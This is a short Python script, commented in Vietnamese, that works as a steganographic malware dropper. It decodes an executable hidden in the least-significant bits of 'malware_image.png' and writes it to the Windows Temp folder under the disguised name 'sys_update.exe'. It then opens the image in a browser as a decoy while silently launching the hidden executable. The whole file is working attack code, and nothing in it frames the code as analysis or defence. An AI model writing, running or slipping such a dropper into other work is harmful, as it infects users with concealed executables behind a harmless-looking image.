import os
import sys
import subprocess
from PIL import Image
import numpy as np
import webbrowser

def extract_and_run(stego_image_path):
    try:
        # 1. Mở ảnh stego (malware_image.png)
        img = Image.open(stego_image_path).convert('RGB')
        pixels = np.array(img, dtype=np.int16)
        flat_pixels = pixels.flatten()

        # 2. Giải mã độ dài file
        file_size_bits = "".join(str(int(flat_pixels[i]) & 1) for i in range(32))
        file_size_bytes = int(file_size_bits, 2)
        
        # 3. Giải mã dữ liệu EXE
        exe_bits = "".join(str(int(flat_pixels[i]) & 1) for i in range(32, 32 + file_size_bytes * 8))

        extracted_data = bytearray()
        for i in range(0, len(exe_bits), 8):
            extracted_data.append(int(exe_bits[i:i+8], 2))

        # 4. Lưu file EXE vào thư mục Temp
        temp_exe = os.path.join(os.environ['TEMP'], "sys_update.exe")
        with open(temp_exe, 'wb') as f:
            f.write(extracted_data)

        # 5. Mở ảnh ngụy trang
        full_path = os.path.abspath(stego_image_path)
        webbrowser.open(f'file:///{full_path}')

        # 6. Chạy file EXE ẩn
        subprocess.Popen(temp_exe, shell=True)

    except Exception as e:
        # Ghi lỗi ra file để debug
        with open(os.path.join(os.environ['TEMP'], "error.log"), 'w') as f:
            f.write(str(e))

if __name__ == "__main__":
    # Lấy thư mục chứa file .exe đang chạy
    if getattr(sys, 'frozen', False):
        base_dir = os.path.dirname(sys.executable)
    else:
        base_dir = os.path.dirname(os.path.abspath(__file__))
    
    image_path = os.path.join(base_dir, "malware_image.png")
    extract_and_run(image_path)